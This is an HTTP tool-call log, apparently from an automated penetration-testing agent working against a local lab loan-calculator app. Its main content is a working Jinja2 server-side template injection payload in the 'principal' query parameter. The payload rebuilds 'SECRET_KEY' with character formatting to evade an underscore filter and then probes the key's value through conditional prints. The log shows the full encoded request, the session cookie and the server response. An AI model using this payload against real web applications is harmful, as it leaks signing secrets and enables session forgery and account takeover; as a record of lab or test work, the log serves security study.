# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: secret_key_underscore_or_yours
- **Call ID**: 3JDI57gZydk05g97M833vwuULf8

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set k='SECRET' ~ ('%c' % 95) ~ 'KEY'%}{%set v = ('%(' ~ k ~ ')s') % config%}{%if v == 'yoursecret'%}{%print(1)%}{%endif%}{%if v == 'your' ~ ('%c' % 95) ~ 'secret'%}{%print(2)%}{%endif%}{%if ('%c' % 95) in v%}{%print(3)%}{%endif%}{%if ('%c' % 95) ~ 'sec' in v%}{%print(4)%}{%endif%}{%if 'rs' in v%}{%print(5)%}{%endif%}{%if 'ty' in v%}{%print(6)%}{%endif%}{%if 'yo' in v%}{%print(7)%}{%endif%}{%if 'our' in v%}{%print(8)%}{%endif%}{%if 'ret' in v%}{%print(9)%}{%endif%}{%if 'et' in v%}{%print(0)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (1253 bytes):
GET /total_loan_payments?principal=%7B%25set+k%3D%27SECRET%27+~+%28%27%25c%27+%25+95%29+~+%27KEY%27%25%7D%7B%25set+v+%3D+%28%27%25%28%27+~+k+~+%27%29s%27%29+%25+config%25%7D%7B%25if+v+%3D%3D+%27yoursecret%27%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+v+%3D%3D+%27your%27+~+%28%27%25c%27+%25+95%29+~+%27secret%27%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+%28%27%25c%27+%25+95%29+in+v%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+%28%27%25c%27+%25+95%29+~+%27sec%27+in+v%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+%27rs%27+in+v%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+%27ty%27+in+v%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+%27yo%27+in+v%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+%27our%27+in+v%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25if+%27ret%27+in+v%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25if+%27et%27+in+v%25%7D%7B%25print%280%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 126ns, connect: 236.913µs, server: 8.608621ms, total: 10.505601ms
[info] response: HTTP/1.1 200 OK (body size: 139)
[info] response packet [size:382] saved to /home/djx/yakit-projects/temp/http-response-2108647431.txt
[info] response packet (382 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:57:05 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 139


        { "loan_principal": "34789049" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
